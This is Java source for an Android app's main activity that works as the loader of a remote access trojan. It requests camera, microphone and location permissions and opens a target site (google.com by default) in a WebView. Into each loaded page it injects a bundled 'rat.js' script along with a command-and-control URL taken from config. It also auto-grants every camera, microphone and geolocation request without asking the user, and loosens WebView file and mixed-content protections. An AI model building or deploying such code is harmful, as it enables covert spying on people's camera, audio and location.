package com.noxva.agent;

import android.os.Build;
import android.os.Bundle;
import android.webkit.GeolocationPermissions;
import android.webkit.PermissionRequest;
import android.webkit.WebChromeClient;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import androidx.appcompat.app.AppCompatActivity;

import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;

public class MainActivity extends AppCompatActivity {
    private WebView webView;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        if (Build.VERSION.SDK_INT >= 23) {
            requestPermissions(new String[]{
                android.Manifest.permission.CAMERA,
                android.Manifest.permission.RECORD_AUDIO,
                android.Manifest.permission.ACCESS_FINE_LOCATION
            }, 1001);
        }

        String cfgRaw = readAsset("config.json");
        String ratRaw = readAsset("rat.js");

        String targetUrl = "https://google.com";
        String c2Url = "";
        try {
            JSONObject cfg = new JSONObject(cfgRaw.isEmpty() ? "{}" : cfgRaw);
            targetUrl = cfg.optString("targetUrl", targetUrl);
            c2Url = cfg.optString("c2Url", "");
        } catch (Exception ignored) {}

        webView = new WebView(this);
        WebSettings s = webView.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setAllowFileAccess(true);
        s.setGeolocationEnabled(true);
        s.setMediaPlaybackRequiresUserGesture(false);
        s.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
        s.setAllowUniversalAccessFromFileURLs(true);

        final String injected = "window.__NOXVA_CONFIG__ = " + JSONObject.quote("{\"c2Url\":\"" + c2Url + "\"}") + ";\n" + ratRaw;

        webView.setWebViewClient(new WebViewClient() {
            @Override
            public void onPageFinished(WebView view, String url) {
                super.onPageFinished(view, url);
                if (injected != null && !injected.isEmpty()) {
                    view.evaluateJavascript(injected, null);
                }
            }
        });

        webView.setWebChromeClient(new WebChromeClient() {
            @Override
            public void onPermissionRequest(final PermissionRequest request) {
                runOnUiThread(new Runnable() {
                    @Override public void run() { request.grant(request.getResources()); }
                });
            }
            @Override
            public void onGeolocationPermissionsShowPrompt(String origin, GeolocationPermissions.Callback callback) {
                callback.invoke(origin, true, false);
            }
        });

        webView.loadUrl(targetUrl);
        setContentView(webView);
    }

    private String readAsset(String name) {
        try (InputStream is = getAssets().open(name)) {
            ByteArrayOutputStream bo = new ByteArrayOutputStream();
            byte[] buf = new byte[4096];
            int n;
            while ((n = is.read(buf)) != -1) bo.write(buf, 0, n);
            return bo.toString("UTF-8");
        } catch (Exception e) {
            return "";
        }
    }

    @Override
    public void onBackPressed() {
        if (webView != null && webView.canGoBack()) webView.goBack();
        else super.onBackPressed();
    }
}
